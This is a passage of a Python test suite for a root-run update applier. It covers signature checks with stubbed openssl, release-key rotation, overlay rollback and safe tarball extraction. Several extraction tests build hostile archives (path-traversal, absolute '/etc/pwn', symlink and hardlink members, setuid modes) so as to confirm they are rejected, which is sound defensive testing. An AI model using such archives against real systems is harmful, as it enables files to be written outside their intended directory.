    bundle.write_bytes(b"bundle bytes")
    (bundle_dir / f"api-{version}.tar.gz.slhdsa.sig").write_bytes(b"sig bytes")
    return bundle


def test_verify_stages_a_root_copy_and_checks_the_signature_with_openssl(
    home: Path, tmp_path: Path
) -> None:
    bindir, argv_log = _openssl_stub(tmp_path, 0)
    bundle = _staged_bundle(home)
    pubkey = tmp_path / "release.pem"
    pubkey.write_text("-----BEGIN PUBLIC KEY-----\n", encoding="utf-8")

    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        {"UPDATE_PUBKEY_PATH": pubkey.as_posix()},
        extra_path=bindir,
    )
    assert "rc=0" in result.stdout, result.stdout + result.stderr

    copy = home / "root-updates" / "bundle" / "api-2.0.1.tar.gz"
    assert copy.read_bytes() == b"bundle bytes"
    assert (copy.parent / "api-2.0.1.tar.gz.slhdsa.sig").read_bytes() == b"sig bytes"
    assert result.stdout.splitlines()[0] == copy.as_posix()

    argv = argv_log.read_text(encoding="utf-8")
    assert "pkeyutl -verify -pubin -inkey" in argv
    assert pubkey.as_posix() in argv
    assert "-rawin -in " + copy.as_posix() in argv
    assert "-sigfile " + copy.as_posix() + ".slhdsa.sig" in argv
    assert bundle.as_posix() not in argv


def test_what_the_checker_stages_is_what_root_can_verify(
    home: Path, tmp_path: Path
) -> None:
    import asyncio
    import hashlib
    from types import SimpleNamespace

    from api.updates import applier, checker
    from api.updates.models import SIG_SUFFIX

    payload = b"bundle bytes"
    release = SimpleNamespace(
        version="2.0.1",
        artifact=SimpleNamespace(sha256=hashlib.sha256(payload).hexdigest()),
    )

    class _Client:
        async def download_bundle(self, _release, destination: Path) -> None:
            destination.parent.mkdir(parents=True, exist_ok=True)
            destination.write_bytes(payload)
            Path(str(destination) + SIG_SUFFIX).write_bytes(b"sig bytes")

    staging = home / "updates"
    asyncio.run(
        checker._stage_bundle(
            _Client(), SimpleNamespace(release=release), staging.as_posix()
        )
    )
    bundle = applier.bundle_path(staging, "2.0.1")
    assert applier.is_verified(staging, "2.0.1")

    bindir, _ = _openssl_stub(tmp_path, 0)
    pubkey = tmp_path / "release.pem"
    pubkey.write_text("k\n", encoding="utf-8")
    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        {"UPDATE_PUBKEY_PATH": pubkey.as_posix()},
        extra_path=bindir,
    )
    assert "rc=0" in result.stdout, result.stdout + result.stderr


def test_verify_refuses_when_openssl_rejects_the_signature(
    home: Path, tmp_path: Path
) -> None:
    bindir, _ = _openssl_stub(tmp_path, 1)
    bundle = _staged_bundle(home)
    pubkey = tmp_path / "release.pem"
    pubkey.write_text("k\n", encoding="utf-8")

    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        {"UPDATE_PUBKEY_PATH": pubkey.as_posix()},
        extra_path=bindir,
    )
    assert "rc=1" in result.stdout, result.stdout + result.stderr
    assert not (
        home / "root-updates" / "bundle"
    ).exists(), "a refused copy must not linger"


def test_verify_refuses_without_a_detached_signature(
    home: Path, tmp_path: Path
) -> None:
    bindir, argv_log = _openssl_stub(tmp_path, 0)
    bundle = _staged_bundle(home)
    (bundle.parent / "api-2.0.1.tar.gz.slhdsa.sig").unlink()
    pubkey = tmp_path / "release.pem"
    pubkey.write_text("k\n", encoding="utf-8")

    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        {"UPDATE_PUBKEY_PATH": pubkey.as_posix()},
        extra_path=bindir,
    )
    assert "rc=1" in result.stdout
    assert not argv_log.exists(), "openssl must not run without a signature"


def test_verify_refuses_without_the_image_public_key(
    home: Path, tmp_path: Path
) -> None:
    bindir, argv_log = _openssl_stub(tmp_path, 0)
    bundle = _staged_bundle(home)
    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        {"UPDATE_PUBKEY_PATH": (tmp_path / "absent.pem").as_posix()},
        extra_path=bindir,
    )
    assert "rc=1" in result.stdout
    assert not argv_log.exists()


def _pem(der: bytes) -> str:
    import base64

    return (
        "-----BEGIN PUBLIC KEY-----\n"
        + base64.b64encode(der).decode("ascii")
        + "\n-----END PUBLIC KEY-----\n"
    )


def _key_id(der: bytes) -> str:
    import hashlib

    return "sha256:" + hashlib.sha256(der).hexdigest()


def _openssl_accepting(tmp_path: Path, good_key: Path) -> tuple[Path, Path]:
    bindir = tmp_path / "bin"
    bindir.mkdir(exist_ok=True)
    argv_log = tmp_path / "openssl-argv.txt"
    stub = bindir / "openssl"
    stub.write_text(
        "#!/bin/sh\n"
        f'printf "%s\\n" "$*" >> "{argv_log.as_posix()}"\n'
        f'case "$*" in *"-inkey {good_key.as_posix()} "*) exit 0 ;; esac\n'
        "exit 1\n",
        encoding="utf-8",
        newline="\n",
    )
    stub.chmod(0o755)
    return bindir, argv_log


def _key_store(
    tmp_path: Path, entries: list[tuple[bytes, str]], anchor_der: bytes
) -> tuple[Path, Path, dict[bytes, Path]]:
    import base64
    import json

    anchor = tmp_path / "anchor.pem"
    anchor.write_text(_pem(slhdsa_spki(anchor_der)), encoding="utf-8", newline="\n")
    anchor.chmod(0o644)
    store = tmp_path / "release-keys"
    store.mkdir(mode=0o755)
    store.chmod(0o755)
    pems: dict[bytes, Path] = {}
    for der, _status in entries:
        path = store / (_key_id(slhdsa_spki(der)).split(":", 1)[-1][:16] + ".pem")
        path.write_text(_pem(slhdsa_spki(der)), encoding="utf-8", newline="\n")
        path.chmod(0o644)
        pems[der] = path
    ks_path = store / "keyset.json"
    ks_path.write_text(
        json.dumps(
            {
                "schema": 1,
                "generated": "2026-09-22T00:00:00Z",
                "sequence": 2,
                "keys": [
                    {
                        "id": _key_id(slhdsa_spki(der)),
                        "algorithm": "SLH-DSA-SHA2-128s",
                        "spki": base64.b64encode(slhdsa_spki(der)).decode("ascii"),
                        "status": s,
                    }
                    for der, s in entries
                ],
            }
        ),
        encoding="utf-8",
    )
    ks_path.chmod(0o644)
    ks_sig = store / "keyset.json.slhdsa.sig"
    ks_sig.write_bytes(b"sig")
    ks_sig.chmod(0o644)
    return anchor, store, pems


def _rotation_env(anchor: Path, store: Path) -> dict[str, str]:
    import sys

    return {
        "UPDATE_PUBKEY_PATH": anchor.as_posix(),
        "UPDATE_KEYSET_DIR": store.as_posix(),
        "UPDATE_ROOT_PYTHON": Path(sys.executable).as_posix(),
    }


def test_verify_accepts_a_bundle_signed_by_a_learned_key(
    home: Path, tmp_path: Path
) -> None:
    anchor, store, pems = _key_store(
        tmp_path, [(b"prod-key", "current"), (b"test-key", "retired")], b"test-key"
    )
    bindir = tmp_path / "bin"
    bindir.mkdir(exist_ok=True)
    argv_log = tmp_path / "openssl-argv.txt"
    stub = bindir / "openssl"
    stub.write_text(
        "#!/bin/sh\n"
        f'printf "%s\\n" "$*" >> "{argv_log.as_posix()}"\n'
        f'case "$*" in *"-inkey {anchor.as_posix()} "*"keyset.json"*) exit 0 ;; esac\n'
        f'case "$*" in *"-inkey {anchor.as_posix()} "*"-in "*"/payload "*) exit 0 ;; esac\n'
        f'case "$*" in *"-inkey {pems[b"prod-key"].as_posix()} "*"api-2.0.1.tar.gz"*) exit 0 ;; esac\n'
        "exit 1\n",
        encoding="utf-8",
        newline="\n",
    )
    stub.chmod(0o755)
    bundle = _staged_bundle(home)

    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        _rotation_env(anchor, store),
        extra_path=bindir,
    )
    assert "rc=0" in result.stdout, result.stdout + result.stderr
    argv = argv_log.read_text(encoding="utf-8")
    assert pems[b"prod-key"].as_posix() in argv
    bundle_checks = [ln for ln in argv.splitlines() if "api-2.0.1.tar.gz" in ln]
    assert bundle_checks and all(anchor.as_posix() not in ln for ln in bundle_checks)


def test_verify_ignores_a_retired_key_whose_pem_survived(
    home: Path, tmp_path: Path
) -> None:
    anchor, store, pems = _key_store(
        tmp_path, [(b"old-key", "retired"), (b"new-key", "current")], b"anchor-key"
    )
    bindir = tmp_path / "bin"
    bindir.mkdir(exist_ok=True)
    argv_log = tmp_path / "openssl-argv.txt"
    stub = bindir / "openssl"
    stub.write_text(
        "#!/bin/sh\n"
        f'printf "%s\\n" "$*" >> "{argv_log.as_posix()}"\n'
        f'case "$*" in *"-inkey {anchor.as_posix()} "*"/payload "*) exit 0 ;; esac\n'
        f'case "$*" in *"-inkey {pems[b"old-key"].as_posix()} "*) exit 0 ;; esac\n'
        "exit 1\n",
        encoding="utf-8",
        newline="\n",
    )
    stub.chmod(0o755)
    bundle = _staged_bundle(home)

    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        _rotation_env(anchor, store),
        extra_path=bindir,
    )
    assert "rc=1" in result.stdout, result.stdout + result.stderr
    assert pems[b"old-key"].as_posix() not in argv_log.read_text(encoding="utf-8")


def test_verify_does_not_resurrect_a_retired_anchor(home: Path, tmp_path: Path) -> None:
    anchor, store, _ = _key_store(tmp_path, [(b"anchor-key", "retired")], b"anchor-key")
    bindir = tmp_path / "bin"
    bindir.mkdir(exist_ok=True)
    argv_log = tmp_path / "openssl-argv.txt"
    stub = bindir / "openssl"
    stub.write_text(
        "#!/bin/sh\n"
        f'printf "%s\\n" "$*" >> "{argv_log.as_posix()}"\n'
        f'case "$*" in *"-inkey {anchor.as_posix()} "*"/payload "*) exit 0 ;; esac\n'
        "exit 1\n",
        encoding="utf-8",
        newline="\n",
    )
    stub.chmod(0o755)
    bundle = _staged_bundle(home)

    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        _rotation_env(anchor, store),
        extra_path=bindir,
    )
    assert "rc=1" in result.stdout, result.stdout + result.stderr
    logged = argv_log.read_text(encoding="utf-8") if argv_log.exists() else ""
    assert "api-2.0.1.tar.gz" not in logged, "retired anchor must not verify a bundle"


def test_verify_falls_back_to_the_anchor_without_an_interpreter(
    home: Path, tmp_path: Path
) -> None:
    anchor, store, _ = _key_store(tmp_path, [(b"new-key", "current")], b"anchor-key")
    bindir, argv_log = _openssl_accepting(tmp_path, anchor)
    bundle = _staged_bundle(home)
    env = _rotation_env(anchor, store)
    env["UPDATE_ROOT_PYTHON"] = (tmp_path / "no-python").as_posix()

    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        env,
        extra_path=bindir,
    )
    assert "rc=0" in result.stdout, result.stdout + result.stderr
    assert anchor.as_posix() in argv_log.read_text(encoding="utf-8")


@_needs_posix_modes
def test_apply_ignores_the_verified_marker_and_asks_openssl(
    home: Path, tmp_path: Path
) -> None:
    bindir, argv_log = _openssl_stub(tmp_path, 1)
    conf = _system_conf(tmp_path / "system.conf", "2.0.0")
    state = _staged_state(home, "scheduled", version="2.0.1")
    _staged_bundle(home)
    (home / "updates" / "bundle" / ".verified").write_text(
        "verified\n", encoding="utf-8"
    )
    pubkey = tmp_path / "release.pem"
    pubkey.write_text("k\n", encoding="utf-8")

    result = _sh(
        f'SYSTEM_CONF="{conf.as_posix()}"; apply_app_track; echo rc=$?',
        home,
        {"UPDATE_PUBKEY_PATH": pubkey.as_posix()},
        extra_path=bindir,
    )
    assert "rc=1" in result.stdout, result.stdout + result.stderr
    assert argv_log.exists(), "the signature must be checked by root itself"
    recorded = _sh(f'ust_get "{state.as_posix()}" last_error', home).stdout
    assert "signature did not verify" in recorded
    phase = _sh(f'ust_get "{state.as_posix()}" phase', home).stdout.strip()
    assert phase == "pending_approval"
    assert not (home / "root-updates" / "rollback").exists() or not list(
        (home / "root-updates" / "rollback").glob("api-*.tar.gz")
    ), "nothing may be snapshotted before the signature passes"


def _raw_tar(path: Path, members: list[tarfile.TarInfo], payload: bytes = b"x") -> Path:
    with tarfile.open(path, "w:gz") as tar:
        for info in members:
            if info.isfile():
                info.size = len(payload)
                import io

                tar.addfile(info, io.BytesIO(payload))
            else:
                tar.addfile(info)
    return path


def _file(name: str) -> tarfile.TarInfo:
    info = tarfile.TarInfo(name)
    info.type = tarfile.REGTYPE
    info.mode = 0o644
    return info


def test_extract_refuses_a_parent_traversal_member(home: Path, tmp_path: Path) -> None:
    bundle = _raw_tar(
        tmp_path / "evil.tar.gz", [_file("api/main.py"), _file("api/../../pwn.py")]
    )
    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)
    assert "rc=1" in result.stdout, result.stdout + result.stderr
    assert not (home / "root-updates" / "api.new").exists()
    assert not (tmp_path / "pwn.py").exists()


def test_extract_refuses_an_absolute_member(home: Path, tmp_path: Path) -> None:
    bundle = _raw_tar(
        tmp_path / "abs.tar.gz", [_file("api/main.py"), _file("/etc/pwn")]
    )
    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)
    assert "rc=1" in result.stdout, result.stdout + result.stderr


def test_extract_refuses_a_symlink_member(home: Path, tmp_path: Path) -> None:
    link = tarfile.TarInfo("api/out")
    link.type = tarfile.SYMTYPE
    link.linkname = "../../.."
    bundle = _raw_tar(
        tmp_path / "link.tar.gz", [_file("api/main.py"), link, _file("api/out/pwn")]
    )
    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)
    assert "rc=1" in result.stdout, result.stdout + result.stderr
    assert not (home / "root-updates" / "api.new").exists()


def test_extract_refuses_a_hardlink_member(home: Path, tmp_path: Path) -> None:
    hard = tarfile.TarInfo("api/hl")
    hard.type = tarfile.LNKTYPE
    hard.linkname = "api/main.py"
    bundle = _raw_tar(tmp_path / "hard.tar.gz", [_file("api/main.py"), hard])
    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)
    assert "rc=1" in result.stdout, result.stdout + result.stderr


@_needs_posix_modes
def test_extract_strips_setuid_and_group_write(home: Path, tmp_path: Path) -> None:
    info = _file("api/main.py")
    info.mode = 0o6777
    bundle = _raw_tar(tmp_path / "suid.tar.gz", [info])
    result = _sh(f'extract_bundle "{bundle.as_posix()}"; echo rc=$?', home)
    assert "rc=0" in result.stdout, result.stdout + result.stderr
    mode = (
        home / "root-updates" / "api.new" / "api" / "main.py"
    ).stat().st_mode & 0o7777
    assert mode & 0o6000 == 0, f"setuid/setgid survived: {oct(mode)}"
    assert mode & 0o022 == 0, f"group/other write survived: {oct(mode)}"


def _scripts_tree(home: Path) -> Path:
    (home / "api").mkdir(exist_ok=True)
    (home / "api" / "main.py").write_text("# running\n", encoding="utf-8")
    scripts = home / "scripts"
    (scripts / "service").mkdir(parents=True, exist_ok=True)
    (scripts / "service" / "helper.sh").write_text(
        "#!/bin/sh\n# old\n", encoding="utf-8"
    )
    (scripts / "maintenance").mkdir(exist_ok=True)
    (scripts / "maintenance" / "gadnet-backup.sh").write_text(
        "#!/bin/sh\n# image-only\n", encoding="utf-8"
    )
    return scripts


def _overlay_bundle(path: Path) -> Path:
    return _bundle(
        path,
        {
            "api/main.py": "print('new')\n",
            "api/.gadnet-scripts/service/helper.sh": "#!/bin/sh\r\n# new\r\n",
            "api/.gadnet-scripts/deployment/init.d/newsvc": "#!/sbin/openrc-run\n",
            "api/.gadnet-scripts/deployment/maintenance/gadnet-apk-update.sh": (
                "#!/bin/sh\n# new apk track\n"
            ),
            "api/.gadnet-scripts/data/table.txt": "plain data\n",
        },
    )


def test_the_overlay_leaves_the_api_tree_and_installs_by_rule(
    home: Path, tmp_path: Path
) -> None:
    scripts = _scripts_tree(home)
    sbin = tmp_path / "sbin"
    sbin.mkdir()
    (sbin / "gadnet-apk-update.sh").write_text("# old copy\n", encoding="utf-8")
    bundle = _overlay_bundle(tmp_path / "api-2.0.1.tar.gz")
    tree = "20260923T000000Z-2.0.1"

    result = _sh(
        f'extract_bundle "{bundle.as_posix()}" && take_scripts_overlay '
        f'&& mkdir -p "$ROLLBACK_DIR" && snapshot_current_tree {tree} '
        f"&& apply_scripts_overlay {tree}; echo rc=$?",
        home,
        {"UST_SBIN_DIR": sbin.as_posix()},
    )
    assert "rc=0" in result.stdout, result.stdout + result.stderr

    assert not (home / "root-updates" / "api.new" / "api" / ".gadnet-scripts").exists()

    helper = scripts / "service" / "helper.sh"
    assert helper.read_bytes() == b"#!/bin/sh\n# new\n", "CR must be stripped"
    if _POSIX_MODES:
        assert helper.stat().st_mode & 0o777 == 0o755
        assert (
            scripts / "deployment" / "init.d" / "newsvc"
        ).stat().st_mode & 0o777 == 0o755
        assert (scripts / "data" / "table.txt").stat().st_mode & 0o777 == 0o644
    assert (scripts / "maintenance" / "gadnet-backup.sh").exists()
    assert "new apk track" in (sbin / "gadnet-apk-update.sh").read_text(
        encoding="utf-8"
    )
    assert sorted(p.name for p in sbin.iterdir()) == ["gadnet-apk-update.sh"]
    assert (home / "root-updates" / "rollback" / f"scripts-{tree}.applied").exists()


def test_a_rollback_takes_the_overlay_back_out(home: Path, tmp_path: Path) -> None:
    scripts = _scripts_tree(home)
    bundle = _overlay_bundle(tmp_path / "api-2.0.1.tar.gz")
    tree = "20260923T000000Z-2.0.1"

    result = _sh(
        f'extract_bundle "{bundle.as_posix()}" && take_scripts_overlay '
        f'&& mkdir -p "$ROLLBACK_DIR" && snapshot_current_tree {tree} '
        f"&& apply_scripts_overlay {tree} && restore_scripts_tree {tree}; echo rc=$?",
        home,
        {"UST_SBIN_DIR": (tmp_path / "no-sbin").as_posix()},
    )
    assert "rc=0" in result.stdout, result.stdout + result.stderr

    assert (scripts / "service" / "helper.sh").read_text(encoding="utf-8") == (
        "#!/bin/sh\n# old\n"
    )
    assert not (scripts / "deployment" / "init.d" / "newsvc").exists()
    assert (scripts / "maintenance" / "gadnet-backup.sh").exists()
    assert not (home / "root-updates" / "rollback" / f"scripts-{tree}.applied").exists()


def test_a_bundle_without_an_overlay_leaves_scripts_alone(
    home: Path, tmp_path: Path
) -> None:
    scripts = _scripts_tree(home)
    before = (scripts / "service" / "helper.sh").read_text(encoding="utf-8")
    bundle = _bundle(tmp_path / "api-2.0.1.tar.gz", {"api/main.py": "x\n"})
    tree = "20260923T000000Z-2.0.1"

    result = _sh(
        f'extract_bundle "{bundle.as_posix()}" && take_scripts_overlay '
        f'&& mkdir -p "$ROLLBACK_DIR" && snapshot_current_tree {tree} '
        f"&& apply_scripts_overlay {tree} && restore_scripts_tree {tree}; echo rc=$?",
        home,
    )
    assert "rc=0" in result.stdout, result.stdout + result.stderr
    assert (scripts / "service" / "helper.sh").read_text(encoding="utf-8") == before
    assert not (home / "root-updates" / "rollback" / f"scripts-{tree}.applied").exists()


def test_relaxed_member_check_only_relaxes_the_character_set(
    home: Path, tmp_path: Path
) -> None:
    spaced = _raw_tar(tmp_path / "spaced.tar.gz", [_file("scripts/odd name.txt")])
    strict = _sh(f'ust_tar_members_ok "{spaced.as_posix()}" scripts; echo rc=$?', home)
    relaxed = _sh(
        f'ust_tar_members_ok "{spaced.as_posix()}" scripts relaxed; echo rc=$?', home
    )
    assert "rc=1" in strict.stdout
    assert "rc=0" in relaxed.stdout, relaxed.stdout + relaxed.stderr

    escaping = _raw_tar(tmp_path / "esc.tar.gz", [_file("scripts/../../etc/x")])
    result = _sh(
        f'ust_tar_members_ok "{escaping.as_posix()}" scripts relaxed; echo rc=$?', home
    )
    assert "rc=1" in result.stdout


def test_verify_refuses_a_replaced_learned_key(home: Path, tmp_path: Path) -> None:
    anchor, store, pems = _key_store(tmp_path, [(b"new-key", "current")], b"anchor-key")
    learned = pems[b"new-key"]
    learned.write_text(_pem(slhdsa_spki(b"other-key")), encoding="utf-8")
    bindir, argv_log = _openssl_accepting(tmp_path, learned)
    bundle = _staged_bundle(home)

    result = _sh(
        f'verify_and_stage_bundle "{bundle.as_posix()}"; echo rc=$?',
        home,
        _rotation_env(anchor, store),
        extra_path=bindir,
    )
    assert "rc=1" in result.stdout, result.stdout + result.stderr
    assert learned.as_posix() not in argv_log.read_text(encoding="utf-8")
